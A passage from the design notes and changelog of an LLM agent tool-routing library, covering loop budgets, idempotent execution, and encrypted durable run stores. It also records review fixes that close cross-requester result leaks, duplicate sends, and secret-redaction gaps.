  re-exports them), and a `Router` built without `limits` uses the cached file of its backend and model ("which the
  validator uses"); an unreadable file warns and falls back to the defaults. Tests point `JEVTOOLS_CACHE_DIR` at a
  temporary directory (autouse fixture), so a developer's cache never changes test results.
- Merge: label echo is normalized in `decode.collect_answers` whatever the probe found: a returned label that is not
  byte-equal to a sent one but equal to exactly one after NFC + casefold (the label uniqueness key, so the mapping is
  unambiguous) is read as that label, with a trace note. `ascii_labels` is recorded but labels are not ASCII-folded
  yet (gap).

## Agent loop, LLM fallbacks, extra sources (`loop.py`, `fallback.py`, `sources/{toolsource,mcp}.py`)

### Agent loop (§6)

- §6.1 steps and caps: a *step* is one fresh round plus the resumes of its prompt; `max_steps` counts fresh rounds.
  Every cap is checked before a new step starts. `max_rounds` counts Jev rounds including resume rounds;
  `max_cost_usd` counts reported `usage.cost`, else input tokens at the $0.042/M list price (an estimate used only
  for the cap — `LoopUsage.cost_usd` stays reported-only, as in `DecisionUsage`); `max_llm_calls` is checked only
  when the router has a Filler, Escalator or text LLM. A cap → `escalate`, rules `loop.max_steps`,
  `loop.max_rounds`, `loop.max_cost`, `loop.max_llm_calls`, reason `budget`. Guard escalations are returned to the
  host; the Agent does not call the router's Escalator for them.
- §6.1 repeat detection: the same `(tool, canonical arguments)` as an earlier *successful* execution of the run, or
  an idempotency key already executed in the session → `escalate`, rule `loop.repeat`, reason `loop`. A call that
  failed before is a retry, not a repeat: read-tier and `idempotent` tools may retry (bounded by the no-progress
  guard); for other tools a direct `execute` of the same call → `escalate`, rule `loop.retry_needs_confirm`
  (§6.5 "retrying an external or critical tool always requires a fresh CONFIRM"); the same call arriving through a
  confirm/clarify resume executes.
- §6.1 no progress: a *new observation* is one whose `(tool, status, content)` hash was not seen in the run;
  `LoopBudget.no_progress_steps` (2) consecutive executions without one → `escalate`, rule `loop.no_progress`.
- §6.1 / P10: the loop ends with `done` on the router's `DONE` outcome, or after an `ok` execution whose decision has
  `gates.done_after ≥ policy.loop.done_after` (rule `P10.loop.done`, reason `done_after`); a failed execution never
  ends the loop.
- §6.1 state: observations are carried in `Context.observations` (not appended as `role: tool` messages), so
  `request` stays the user's request and `history` is unchanged; `mode="loop"` is passed to the router on every
  fresh step. An observation's step number is 1 + the highest step already in the context.
- §6.5 idempotency is per `Agent` (the session): executed keys map to their observations; `Agent.execute(call)`
  returns the stored observation for a known key; resuming a pending that was already resumed replays the first
  `LoopResult` (whatever the new selection or reply) and executes nothing. Per-tool executors receive
  `idempotency_key=` only when they declare that parameter (`**kwargs` does not count); a dispatcher receives the
  `ToolCall`; an MCP `ClientSession`-like executor (has `call_tool`, is not callable) receives
  `meta={"jevtools/idempotency_key": key}` when its `call_tool` accepts `meta`. `jevtools.adapters.mcp` uses the
  same constant, result helpers and `ingest_observation` (merge: one implementation of MCP result handling).
  (Amended for concurrent resumes: Review fixes, "§6.5 concurrent resumes and executions"; for Agents sharing a
  durable run store: "§6.5 idempotency across processes"; replays only for the run's own requester: "§6.5 an Agent
  resumes a run only for its requester".)
- §6.5 retries: `LoopBudget.max_retries` (1) automatic retries, only for read-tier or `idempotent: true` tools; an
  exception and an MCP `isError: true` result are both failures; the last attempt's observation is kept.
- §6.5 TOCTOU: the router revalidates every resumed decision against the context the Agent passes
  (`Agent.resume(..., context=…)` replaces it, e.g. with fresh registries). An optional host hook
  `revalidate(call, context)` runs before any delayed call executes; problems → no execution, a step note, and a new
  step (re-plan).
- §6.3 observations: `ingest_observation` returns `LoopObservation`, an `Observation` subclass adding `items`,
  `handle` and `error`, so `Context`, `build_state` and the resolvers are unchanged (the extra fields enter the
  Context document hash). Typed items come from `x-jev.emits` (`items`, `key`, `label`, `describe`, `types`),
  else from an MCP `outputSchema`'s first array-of-objects property (key: a `uri/email/uuid`-format or
  `id/url/uri/email/path/key` property; label: `title/name/label/subject`); the item type is the key field's name
  (`url`, `id`) or `item`. Unknown JSON gives `leaf` items with their JSONPath; text and JSON string leaves give
  regex entities `email url uuid ipv4 iban money date id path` (`money` normalized to `"4820.00 CHF"`). (Amended:
  Review fixes, "§6.3 observation entities use the shared extractors".)
- §6.2 previews: the whole rendering when it fits `preview_chars` (1,200), else BM25-ranked chunks (sentences
  grouped to ≈280 characters; JSON as `path: value` lines), then the first chunk, then the rest while they fit, in
  document order, joined by ` … `. Summaries: `N words` (text), `N items` (typed items or a top-level array),
  `N fields` (objects), the error text for errors. (Amended: one implementation, `jevtools.preview`, also serves
  drop-in `role: tool` messages — Review fixes, "§6.2 one preview implementation".)
- §6.4 entity store: one entity per `(type, canonical value)`; a merge keeps the newest turn/step and label, the
  most trusted origin seen, and `pinned` once set. Executed calls pin their identity-stakes, non-text values (list
  items one by one): type = a specific tag (`email`, `account_id`, `path`, `url`…), else the format, else the kind;
  origin = the bound value's channel from the trace (`user` if unknown). Observation items (not leaves) enter with
  origin `tool_output`. Assistant turns add regex entities (origin `history`) and registry rows named by the full
  value of their first `match` field (origin `registry`, value = the row key). `to_json()` is the canonical JSON
  string `{"entities": [...]}` (what `Context.to_doc` embeds). §6.2's "keep history turns that mention pinned
  entities" is `EntityStore.mentions_pinned(text)`; the planner's state cut (`plan.cut_state(keep=…)`, fed by
  `plan.pinned_mentions(ctx)`) drops unpinned turns first, oldest first, and pinned ones only when nothing else is
  left and the state is still too large. (Amended: Review fixes, "§6.4 a coreference binding never launders
  trust".)
- §6.1 resume rounds (merge): a CONFIRM/CLARIFY raised in loop mode records `"loop": true` in `Pending.state`; its
  free-text resume round (and a recompile after expiry) keeps loop semantics, so it asks `done_after` even before
  the first observation exists, and the confirmed execution can end the run without one more round. Turn-mode
  pendings are unchanged.
- §3.8.5 resume scope in the loop (2026-12-09): the Agent never passed `scope=`, so a host that resumes cards under
  a principal (`Router.decide(scope=)`) could not drive a loop for one, and every loop decision of two requesters with
  the same profile and the same conversation shared ids → `Agent.run`/`arun`/`resume`/`aresume(scope=)` pass the
  scope to every `router.decide`/`adecide`/`resume`/`aresume` of the run, **only when it is set**
  (`**({"scope": s} if s is not None else {})`), so a host router whose methods take no `scope` keyword (a duck
  type, the golden `ContextLog.resume`) keeps working and a default Agent sends exactly what it sent before. A run
  paused under a scope resumes only under it: the router refuses another scope, or none, with `PendingScopeError`
  (the handle records the scope's keyed tag). (Amended the same day by "§6.5 paused runs across processes": the Agent
  records the scope's keyed tag on the paused run and refuses another scope itself, inside the run store's claim, so
  nothing is claimed; a durable run store requires `scope=` on every `run`, `resume` and `execute`, a `UsageError`
  before any effect. A run *another* Agent paused (restored from a durable store, or paused by another Agent sharing
  an in-memory store) is admitted only for the same scope (`PendingScopeError`), requester (a keyed tag of `requester_sha256`;
  `PendingScopeError`, amended: "§6.5 a shared in-memory store refuses another requester as an id never issued"),
  policy and catalog digests, with `trusted_tools` no wider and `secret_fields` no narrower than the pausing context's
  (these last `RunAdmissionError`, a `PendingScopeError`), and only with its sealed handle: a `Pending` the host passes must
  equal the stored one field for field (`model_dump(mode="json")`), else `RunRecordError`. It resumes under the
  resumer's context, never the pausing Agent's base.)
- §6.5 paused runs across processes (2026-12-09; roadmap item 4, piece C, part 1): a paused run lived in
  `Agent._paused` only; another process rebuilt a bare run from `Pending.state["messages"]` (no observations, steps,
  usage or budget state) and could not find a handle by `str` id → `Agent(runs=)` takes a `jevtools.runs.RunStore`.
  `InMemoryRunStore` (the default) holds the live `PausedRun` objects (`_Run` renamed; its `repr` shows ids and
  counts only) by pending id, so a default Agent pauses, resumes, rebuilds and replays as before. A *durable* store
  (`durable = True`, one other processes read) needs an explicit `Router(id_key=...)` (the process-random default is a
  `ConfigError`), a store key of its own (`uses_key` must not match the `id_key` or `trace_key`), and binds a keyed tag
  of the `id_key` on first use (another `id_key` is a `ConfigError`). Its rows are keyed by a principal,
  `secret_tag(id_key, "run-principal", requester_sha256, scope)`, so another requester or scope finds no row.
  `jevtools.runs` holds the codec a durable store uses: `seal_record` / `open_record` (HMAC-SHA256 under the
  store's key over the format, row key, kind and exact payload bytes, `json.dumps` and not the canonical form, so
  no text is NFC-folded; the MAC is compared before anything is parsed; checks `cipher`, `prefix`, `mac`, `json`,
  `format`, `kind`, `key`, `expires_at_format`; expiry is the store's to judge, after the MAC), `run_document`
  (refuses, as `RunStoreError` naming the part, a run whose turns, observations, snapshot entities or handle would
  not decode to the same values and types: a `datetime`, `tuple`, `set`, `bytes`, `Decimal`, NaN or model in a
  result's content) and `run_from_document` (decode invariants under a valid MAC: `extra="forbid"` models, observation
  classes `Observation`/`LoopObservation`, every item `tool_output`, every entity `history`, outcomes `ok`/`error`,
  counters not negative, the handle's id the row's, the body's principal the row's). Not stored: the base context
  (only keyed tags of its requester and scope), earlier `Decision`s and callables; steps keep redacted calls; the
  call's outward view (`ToolCall._shown`) is stored beside the handle so a restored call's `repr` stays redacted.
  A resume claims the run inside the store, after admission (a refusal claims nothing), and a durable store
  tombstones every paused row of the same principal showing the same call (`call_tag`, a keyed tag of the router's
  call identity) for the run's lifetime, outliving the 15-minute card and `SharedCards` marks; a router error or a
  cancellation before any executor ran puts the run and those siblings back (`release_run`; a release that fails
  leaves them claimed, with a note on the exception the caller receives: the Agent's drivers throw an effect's error
  into the flow, so the note lands on it and not on a `GeneratorExit`). This holds for the default store too: a resume that raises
  before executing no longer loses its run, and the next resume finds it instead of rebuilding it. `resume()` with
  neither a selection nor a reply is refused by the Agent (`UsageError`) before the store's claim (a replay of an
  answered pending still comes first). In a durable store a missing, expired or evicted run is
  `UnknownPendingError` (never rebuilt) and a claimed one `PendingSpentError`. A restored run's `steps`, observations,
  usage, step count and notes continue the paused run; its `decisions` start at the restore; its entity snapshot
  is merged (below); its pending hides the resumer's profile secrets in `repr`. A pause the store refuses (it fails,
  the run does not round-trip, a tombstone holds the id) escalates `loop.store_error` (reason `store`) with no
  pending. The run store's errors (`RunStoreError`, `RunRecordError`, `ExecutionInDoubt`, `RunAdmissionError`) are
  `jevtools.errors` names, not re-exported from `jevtools` as `TraceStoreError` is: they belong to the opt-in run
  store, whose host imports `jevtools.runs` or a store adapter anyway, none propagates out of a backend call, and
  `RunAdmissionError` and `ExecutionInDoubt` are caught as the `PendingScopeError` and `RunStoreError` they subclass
  (recorded in round 3 of the review of op2/integrate; `tests/unit/test_errors.py` cites this entry). Part 2 (the same
  day) adds the reference durable store, `SqliteRunStore` (below, "§6.5 the SQLite run store").
- §6.5 idempotency across processes (2026-12-09; amends "§6.5 idempotency is per `Agent`"): the session spans every
  Agent sharing a durable store, per scope (the owner, below). Execution is at-most-once: `Agent._execute` claims the key in the
  store's ledger (`begin_execution`, a random token) before the executor runs and records it done
  (`finish_execution`) after. A key running elsewhere, interrupted while its executor ran (`abort_execution`: a durable
  store keeps the row running) or whose row does not verify is *in doubt* and never executed again automatically:
  the loop escalates `loop.in_doubt` (reason `in_doubt`), `Agent.execute` raises `ExecutionInDoubt`. A store error
  before the call escalates `loop.store_error` (`Agent.execute`: `RunStoreError`); one after it leaves a note and the
  key in doubt. A key done elsewhere for the same owner (the scope) is a repeat (`loop.repeat`), and `Agent.execute`
  replays its observation; `execute(scope=)` names the owner, and `context=` only the request's profile (amended,
  review of op2/integrate, round 3: this said `execute(context=, scope=)` named the run principal, which includes the
  requester; the ledger is keyed by the owner, below). `InMemoryRunStore`'s ledger forgets an
  interrupted key, so with the default store a key may run again after an interruption, as before. The run's
  repeat and no-progress hashes are keyed (`secret_tag(id_key, "run-call" | "run-content", ...)`): an unkeyed hash of
  a call or result holding a secret would let a reader of a stored run check a guess. `Agent.executed` keeps its
  meaning (per Agent, by key), but a key is replayed from it only to the owner that ran it (part 2: the I17
  property test found an Agent handing alice's observation to bob when both used one key, which a host can do with
  hand-made keys; router-made keys mix the scope in). The owner is the scope alone (`jevtools.runs.owner_tag`), not
  the requester: the ledger rows are keyed by it, so a key runs at most once per scope, whatever context each call
  passes, and runs without a scope share one owner, so a default Agent dedupes by the key alone, as before stores
  (the repair below, "§6.5 a key belongs to its scope, not to one request's profile"). Another scope's key goes to
  the ledger, runs once for it and replaces the entry; the first scope's next call replays its own done row. An entry
  the host put into `executed` itself has no owner and replays as before. The repeat check of the loop reads the same
  way, and a test now covers it.
- §6.5 the SQLite run store (2026-12-09; piece C, part 2): `jevtools.adapters.runs_sqlite.SqliteRunStore(path,
  key=..., cipher=... | plaintext=True)` is the reference durable store, stdlib only. Its key needs 32 bytes (a `str`
  is UTF-8 encoded); a store without `cipher=` (anything with `encrypt`/`decrypt`, e.g. Fernet) needs an explicit
  `plaintext=True`, and both together are refused (`ConfigError`), because SECURITY.md requires persisted handles to
  be encrypted at rest and the rows hold handles, user turns and tool output; the file is created owner-only either
  way, and an existing file open to group or others is refused (below, "the SQLite run store refuses an open file").
  Every method is one `BEGIN IMMEDIATE` transaction on a per-thread connection; a SQLite failure (a lock held
  past `timeout`) is a `RunStoreError`, never a bare `sqlite3` error. Deadlines: a paused run `ttl` (24 h) after it was
  put; a tombstone (claimed or sibling) no earlier than the paused row's and at least `ttl` after the claim; a running
  ledger row and the binding row never; a done row `executed_ttl` (7 days) after it finished. Every write
  (`put_run`, `claim_run`, `begin_execution`, `finish_execution`) deletes the rows past their deadline, with
  `secure_delete` on, so their bytes leave the file; past `max_entries` the store also drops the oldest paused runs
  (never the one just put); tombstones and ledger rows are never evicted before their time. The index columns (`kind`, `state`, `principal`, `call_tag`, `deadline`) only
  order and find rows: a claim looks for siblings over the row keys (`run:<principal>:…`, bound by every row's MAC)
  and spends a row only when its verified body carries the call's tag, so editing an index column hides no sibling.
  A release puts back exactly the bytes the claim replaced, which the claim object carries (no store-side memory
  outlives it); a claim this store did not make, or a key another claim now holds, releases nothing (fail closed).
  `abort_execution` keeps the row `running`: the design's pseudo-code aborts on every interruption and its failure
  table keeps interrupted keys in doubt, and keeping the row satisfies both. `in_doubt()` lists the row keys of
  running and unverifiable ledger rows, for the host to resolve by checking the side effect and deleting the row. A
  done row past `executed_ttl` counts as absent, so its key may run again; a running row never expires. Expiry uses
  the store's clock, so the processes sharing a file must agree on the time. The MAC proves a row authentic, not
  current: deleting a running, done or tombstone row, or restoring an old paused row, is not detected (THREAT_MODEL
  A10). The store logs nothing.
- §6.4 entity store across processes (2026-12-09): a stored run carries only the entities its own steps added or
  touched (`PausedRun.entity_ids`, snapshot taken at the pause), never the whole store. A run another Agent paused
  merges them, into an entity store of its own (`PausedRun.entities`; the repair below, "§6.4 a restored run's
  entities stay in the run"), with `EntityStore.merge_restored`, which never raises trust: an entity the resumer holds keeps the less
  trusted of the two origins and its own `pinned`, and a `registry` entity whose `tool` the resumer does not trust
  comes in as `tool_output`. Decoding refuses non-`history` entity channels and non-`tool_output` item channels even
  under a valid MAC.
- §3.8.5 clicks and confirms across processes (2026-12-09; a limit of piece C): `parse_short_reply` turns `yes`,
  `ok`, `send`, `cancel`, an option's number or an option's text into a click, and a click in a process whose router
  did not raise the card (no `_live` state) recompiles, so a confirm card cannot be confirmed across processes; the
  card comes back and nothing executes. A clarify answered in free text resumes, but without the router's live state
  the resume round also lacks the candidates the card carried (`_carried_candidates`: the drafted subject and body of
  an email, for one), so its decision may differ from the in-process one (another clarify, where the card's drafts
  were needed); a clarify over values the conversation itself holds decides the same. The Agent never turns a click
  into a reply (an option's label may come from a tool result). Persisting the router's live card state is piece D.
- §6.5 / §14 what a stored run holds (2026-12-09): a secret slot's real value only in the handle (jevtools writes it);
  the user's turns, tool output and entities may hold what the user or a tool wrote, and a done ledger row a tool's
  full output (kept `EXECUTED_TTL`, 7 days, for `Agent.execute` replay; `SqliteRunStore` deletes it, bytes
  overwritten, at its next write after that). A durable store must be encrypted at rest
  (`SqliteRunStore(cipher=)`, or `plaintext=True` with the file on an encrypted disk), as SECURITY.md requires of
  persisted handles. Everything jevtools
  itself writes beside them (steps, the call's outward view, notes, every tag and row key) holds no profile secret,
  and every per-run hash and tag is keyed under the `id_key`. Errors name a row key, a check or a part of a run,
  never a value.
- §6.5 a key belongs to its scope, not to one request's profile (2026-12-09, review of piece C): the per-principal
  replay keyed an executed key by `principal_tag(requester_sha256, scope)`, and `execute()` without `context=` took
  the router's context, so a host that ran a call under a per-request context (one more profile field) and then
  re-offered it through `agent.execute(call)` sent the email twice; on main the key alone deduped it, and a durable
  store re-ran it for the same scope → the ledger, `Agent.executed`'s owner and the repeat check of the loop use
  `owner_tag(id_key, scope)` (the scope alone; `""` without one), and the ledger methods of a `RunStore` receive it as
  their `principal` (rows `exec:<owner>:<key>`). Paused runs stay keyed by requester and scope. A key runs at most
  once per scope across the Agents sharing a store; a default Agent without a scope dedupes by the key alone, as on
  main. The Agent and `execute()` docstrings say so.
- §6.5 a finished resume replays only to its scope (2026-12-09, review of piece C): `Agent._results` was keyed by the
  pending id and checked before the principal, the claim and admission, so on an Agent serving several scopes (the
  durable design) bob's `resume(alice_pid, scope="bob")` returned alice's whole `LoopResult` → `_results` is keyed by
  `(owner, pending id)`; another scope misses it and goes on to the run store, which finds no run for it
  (`UnknownPendingError` in a durable store; the router's refusal in memory). The replay still comes first for the
  scope that resumed, as before.
- §6.4 a restored run's entities stay in the run (2026-12-09, review of piece C): `_claimed_run` merged a restored
  run's snapshot into the Agent-wide `EntityStore`, which every run of that Agent reads, so on an Agent serving many
  scopes alice's pinned values (with `user`/`author` origins) became coreference candidates for bob → a run another
  Agent paused resumes with an entity store of its own (`PausedRun.entities`) that holds its snapshot (merged with
  `merge_restored`, so the registry downgrade holds) and what its later steps add; its `LoopResult.entities` is that
  store, and the resuming Agent's store is never written. A run the Agent paused itself reads and writes the Agent's
  store, as before (entities of one Agent's own executions were already shared; scope that store yourself, or use one
  Agent per user, if one Agent serves several users).
- §6.5 a foreign run resumes as a copy (2026-12-09, review of piece C): with a shared `InMemoryRunStore` the claimed
  object is the pausing Agent's live run, and `_claimed_run` changed it in place (the resumer's base, a "restored"
  note, `hide()` on the router's own `Pending`), so a resume that failed put the changed object back and the owner
  later decided on the other Agent's context → a run another Agent paused is copied (`_copied`: its own lists, usage
  and a copied `Pending` that is hidden), and a release puts back the object the claim took, unchanged.
- §6.5 the pausing Agent resumes a durable run by id with its sealed handle (2026-12-09, review of piece C): a `str`
  id from the pausing Agent went to `router.resume(str)`, which forgets a card after `PENDING_TTL` (15 minutes) or
  past `LIVE_MAX`, so a durable run (24 hours) could be resumed by id only in another process → with a durable store,
  a `str` id the router no longer holds resumes with the run's sealed handle (design 5.2), which the router
  recompiles once the card expired. A `str` the router still holds, a host's `Pending`, and every resume through the
  default store, are passed as before.
- §6.5 a binding row that does not verify (2026-12-09, review of piece C): any `RunStoreError` from `bind` became
  "bound to another id_key" (`from None`), so a second process with the right `id_key` and another store key or
  cipher was told to fix its `id_key` → a `RunRecordError` (the row does not verify) is a `ConfigError` naming the
  store key or cipher, and every other bind failure keeps the id_key message; both chain the store's error as the
  cause.
- §6.5 the SQLite run store purges at every write (2026-12-09, review of piece C): expired rows were deleted only past
  `max_entries` (10,000), so below it a done row's tool output and a paused run's handle stayed in the file
  indefinitely, though treated as absent, against SECURITY.md's "for 7 days" → every write deletes the rows past their
  deadline (never a running or binding row), and `PRAGMA secure_delete = ON` overwrites their bytes. A row is deleted
  by its `deadline` column, verified or not: whoever can write the file can delete a row anyway (A10). New tests also
  pin two documented properties no test reached: editing a row's `principal` and `call_tag` columns hides no sibling
  from a claim, and a stale release (a first claim released again after a second claim took the run) puts nothing
  back.
- §6.5 the SQLite run store refuses an open file (2026-12-09, before 0.5.0): the store created its file owner-only but
  opened an existing one whatever its mode, so a 0644 file (made by hand, or copied) left every row, handles, user
  turns and tool output, readable by every local user, with only the docs to say so → `SqliteRunStore` refuses
  (`ConfigError`, "chmod 600 it, or choose another path") an existing file that is a symlink, not a regular file,
  another user's or readable or writable by group or others, as the proxy's decision log refuses its file
  (`[serve.log] decisions`, §7.2.4), and never chmods it. A `-journal`, `-wal` or `-shm` file left beside it is held
  to the same rules (review of 0.5.0): SQLite reuses a leftover WAL as it finds it, so after `chmod 600` on the
  database alone a 0644 WAL left by a crash still took every new row; one SQLite creates itself gets the database
  file's mode. A new file is created with `O_EXCL` and `O_NOFOLLOW`, so a dangling symlink at the path is refused, not
  followed. On a platform without POSIX owners (Windows) only the symlink and regular-file checks apply. SQLite then
  opens the file by path: whoever can write the directory could still swap it after the check, which the store cannot
  prevent (keep it in a directory only the service user writes). `SqlitePendingStore` keeps its existing behaviour (an
  existing file keeps its mode).
- §6.5 an Agent resumes a run only for its requester (2026-12-09): `Agent.resume`/`aresume` looked a pending id up in
  the agent's own memory before the router saw the resume. An id whose resume had finished returned the stored
  `LoopResult` at once, and an id with a paused run took that run out of `_paused` and only then reached
  `Router.resume`, whose scope check (`_refuse_scope`) runs first there. An agent serving several requesters
  (`run(..., context=…)`) therefore gave whoever passed another requester's context and a leaked or guessed id the
  owner's whole result (its decisions, the call arguments, an e-mail body with the invoice text, the observations);
  on a live card the router refused that requester, but the owner's paused run was already gone, so the owner's
  click rebuilt the run from the handle ("resumed … without its paused run"): the earlier steps and observations
  were lost and the budget caps counted from zero. An id never issued raised a bare `KeyError` from
  `router.pendings[...]`, where a foreign live id raised `PendingScopeError` and a finished one returned a result, so
  the outcome said which ids the agent held. → The agent records the requester (`Context.requester_sha256`) of the
  run each pending id paused (`Agent._owners`; a run rebuilt from its handle records it when its resume finishes). A
  resume that passes a `context` of another requester than the one recorded for its id (by str id or by handle) is
  refused first, before the resume is claimed, a result replayed or a paused run taken, and as an id never issued:
  `UnknownPendingError` (a `KeyError`) with the router's message for an id of that length (`unknown pending id (a N-
  character id)`, now built by `UnknownPendingError.for_id`, which `Router._unknown` uses too) and no `pending_id`.
  Merged with the run store (piece C): the check runs after the durable store's `scope=` check and before the run
  store's claim; replays stay keyed by `(owner, pending id)` as well. An id the agent holds no run of and the router
  holds no card of raises the same error rather than a bare
  `KeyError`. The owner's resume and replays are unchanged. Not changed: a resume without a `context` runs as the
  run's own requester (its context, as `Router.resume` without one uses the deciding context), so a host resuming for
  several requesters passes each one's context; a pending the agent holds no run of (another `Agent`, a restarted
  process) goes to `Router.resume` with its refusals (amended: unless the run store holds or handed over its run, "§6.5
  a shared in-memory store refuses another requester as an id never issued"), `PendingScopeError` for a card the router holds for another
  requester ("§7.2.4 a str id is checked before it is claimed", residual). Tests:
  `tests/loop/test_resume_scope.py` (four),
  `tests/property/test_pending_store.py::test_an_agent_never_resumes_nor_replays_a_run_for_another_requester`.
- §6.5 the requester check holds while a resume waits on the claim (2026-12-09, review of op2/integrate): the check
  above ran once, before the `resume:<id>` claim, and an Agent that did not pause the run (a run claimed from another
  Agent through the run store, or rebuilt from its handle) records its owner only when the owner's resume finishes.
  A stranger's resume of the same id arriving while the owner's resume ran (the router deciding, the executor
  running) passed the check, waited on the claim, and then read `_results[(owner(scope), id)]`, keyed by the scope
  alone, so under the same scope (or without one) it got the owner's whole `LoopResult`: decisions, the e-mail body
  with the invoice text, observations. Run sequentially, the same stranger was refused. → The check runs again once
  the claim is held, before the replay lookup (`Agent._refuse_another_requester`). The merged Agent docstring says
  so. Tests: `tests/loop/test_resume_scope.py::test_a_strangers_resume_waiting_on_the_owners_claim_is_refused_not_replayed`,
  `tests/loop/test_resume_scope.py::test_a_strangers_aresume_gathered_with_the_owners_on_another_agent_is_refused`,
  `tests/property/test_pending_store.py::test_a_strangers_resume_waiting_on_the_owners_never_gets_the_owners_result`.
  The Agent property test of I11 read `Agent._paused`, which the run store replaced (`Agent.runs`, `Agent._own`), and
  failed on every example; it now compares the run store's runs and ledger, `_own`, `_results`, `_owners`, what was
  sent and `Agent.executed`.
- §6.5 a durable Agent's requester refusal reads as its miss (2026-12-09, review of op2/integrate): with a durable
  run store the requester refusal raised the router's `unknown pending id (a N-character id)`, while an id the store
  holds no run of raised `no paused run (N-character id) for this requester and scope (…)`, so a stranger with a
  leaked id could tell which ids the Agent paused or resumed, against "as an id never issued" above. → Both build
  the refusal in one place (`Agent._unknown`): the router's message with the default store, the store's miss with a
  durable one (naming the id only when the caller passed a `Pending`). Test:
  `tests/loop/test_resume_scope.py::test_a_durable_agent_refuses_another_requester_as_it_refuses_an_id_never_issued`.
- §6.5 a shared in-memory store refuses another requester as an id never issued (2026-12-09, review of
  op2/integrate, round 3): the requester refusal above acts only on an id this Agent recorded an owner for. Agents
  sharing one `InMemoryRunStore` (documented, and tested) do not record each other's runs, so a stranger's resume on
  the Agent that did not pause the run reached the store's claim, keyed by pending id alone, and `_admit` raised
  `PendingScopeError` naming the id (`was paused for a different requester`, or `under another requester scope` when
  the stranger also passed another scope), where an id never issued raises `UnknownPendingError` (`unknown pending
  id (a 20-character id)`): a stranger with leaked ids could tell which are live paused runs, against `Agent.resume`'s
  "one refusal for both". → `_admit` checks the requester of a run another Agent paused first, before its scope, and
  refuses it with `Agent._unknown` (the router's message, no `pending_id`; a durable store's miss with a durable
  store). Another scope of the same requester is still `PendingScopeError`, the policy, catalog and host checks still
  `RunAdmissionError`. The I11 entries and the `Agent.resume` docstring hold for this route too. Tests:
  `tests/loop/test_run_store.py::test_a_stranger_on_an_agent_sharing_the_in_memory_store_is_refused_as_an_id_never_issued`,
  `tests/loop/test_run_store.py::test_a_foreign_run_in_a_shared_in_memory_store_is_admitted_fully`.
- §6.5 a run claimed from a shared in-memory store never resumes again (2026-12-09, review of op2/integrate, round 3):
  `InMemoryRunStore.claim_run` deleted a claimed run and remembered nothing, so a later claim of the id returned
  `None`, the answer for an id never stored, and `Agent._resume` took a non-durable `None` for a restarted process
  and rebuilt the run from `router.pendings` or the handle. With two Agents over two routers sharing the store, after
  Agent two resumed the run Agent one's router still held the live card: one's resume of the same id ran the reply's
  call again under a new idempotency key (100 of 100 threaded iterations; a confirm card's send twice, sequentially),
  and once the owner's resume had taken the run, a stranger's resume on another Agent with the handle was rebuilt
  under the stranger's context, past admission. On main the second Agent failed (`KeyError`) and the step ran once.
  → The in-memory store tombstones a claimed id and every paused run of the same `call_tag` (a durable store's
  sibling rule), keeping what admission reads (`_admission_view`; a spent sibling whole); a later claim of a
  tombstoned id is admitted as the run was (another requester `UnknownPendingError`, above) and then `RunTaken`, so
  the Agent raises `PendingSpentError` and never rebuilds the run. `release_run` puts back the run and the siblings
  of that claim's token only (a forged or stale release changes nothing). The newest `TAKEN_MAX` (10,000) claimed ids
  are remembered (`InMemoryRunStore(taken_max=)`); an older one reads as never stored again (amended the same day by
  "§6.5 an in-memory tombstone outlives its card": a tombstone younger than `PENDING_TTL` is kept over the cap).
  Pausing again under a claimed id replaces its tombstone, so a default Agent pauses and resumes as before. Tests:
  `tests/loop/test_run_store.py::test_a_run_another_agent_resumed_through_the_shared_in_memory_store_never_resumes_again`,
  `tests/loop/test_run_store.py::test_a_stranger_after_the_owners_resume_on_the_shared_in_memory_store_is_refused_as_an_id_never_issued`,
  `tests/loop/test_run_store.py::test_the_in_memory_store_tombstones_a_claimed_run_and_its_siblings_and_release_reverts_them`.
- §6.4 an executed call without its record view keeps its arguments (2026-12-09, review of op2/integrate):
  `Agent._execute` recorded `call.redacted_arguments` in the observation, which is `{}` for a call without its record
  view ("§3.10 / §14 a decision without its record view": rebuilt with `model_validate`, built by hand). A drop-in
  host running the LLM's queued call through `Agent.execute(ToolCall.model_validate(...))` got an observation with no
  arguments, so a trusted lookup whose result only repeats its argument (`{"order_id": "gift_card_8765432"}`) had no
  echoes, vouched, and `Router.check` grounded a refund to that LLM-written payment id (`C2.check.grounded`, where main
  gives `C1.check.ungrounded`); the run store's ledger kept and replayed that observation. → Such a call's observation
  records its arguments with its secret paths and every profile secret of the context the marker, as the trace keeps
  such a call (`Agent._recorded_arguments`, `Redactor.arguments` of `ToolCall._path_redacted`); a call with its view
  records `redacted_arguments`, as before. Tests: `tests/loop/test_agent.py::test_execute_of_a_call_without_its_view_keeps_its_arguments_in_the_observation`,
  `tests/unit/test_secret_redaction.py::test_execute_of_a_call_without_its_view_records_no_profile_secret`.
- §6.4 the MCP observation of a call without its record view keeps its arguments too (2026-12-09, review of
  op2/integrate, round 3; amends "§3.10 / §14 a decision without its record view" and the entry above): the entry above
  fixed `Agent._execute` only. `adapters.mcp.to_observation` took the arguments from
  `Decision._call_record_arguments`, which returned `{}` for a call of a decision rebuilt from a dump whose trace is
  gone (`Decision.trace` is optional) and for every emitted call other than `decision.call`; a host that kept the
  checked lookup as a dump, ran it over MCP and built its observation got no echoes, the echo-only result vouched,
  and `Router.check` grounded the refund (`C2.check.grounded`, live `C1.check.ungrounded`). → `to_observation` takes
  `catalog=` and `context=`. Such a call's arguments come from the trace as before; else from the call, with its
  secret paths, the catalog's secret slots and every profile secret of `context` (and of the decision's record view,
  when it kept one) the marker, as `Agent.execute` records it. A call nothing could hide the profile secrets of (no
  record view, no trace of it, no `context`) raises `UsageError` naming `context=`: `{}` launders, the call's
  arguments in clear would put a profile secret in a record (amended the same day by "§6.4 an observation without its
  call's view needs the catalog": `catalog=` is required too). Tests:
  `tests/adapters/test_mcp.py::test_the_observation_of_a_rebuilt_lookup_without_its_trace_never_vouches_for_its_echo`,
  `tests/unit/test_secret_redaction.py::test_the_mcp_observation_of_a_rebuilt_call_without_its_trace_hides_secrets_with_the_context`,
  `tests/unit/test_secret_redaction.py::test_the_calls_of_a_rebuilt_decision_print_no_secret`.
- §6.4 an observation without its call's view needs the catalog (2026-12-09, review of op2/integrate, round 4; amends
  the entry above): `to_observation(context=)` without `catalog=` of a call with neither its record view nor its trace
  hid the context's profile secrets but not a catalog-declared secret slot filled from a nested profile field under a
  name that is no secret name (`door` with `default_from: user.office.door`), so the door code went into the
  observation's arguments, a record, in clear; the `UsageError` named `catalog=` only in parentheses. Before round 3
  the same path recorded `{}` (laundering, no leak). It is the defect "§6.5 a stored step call hides what its
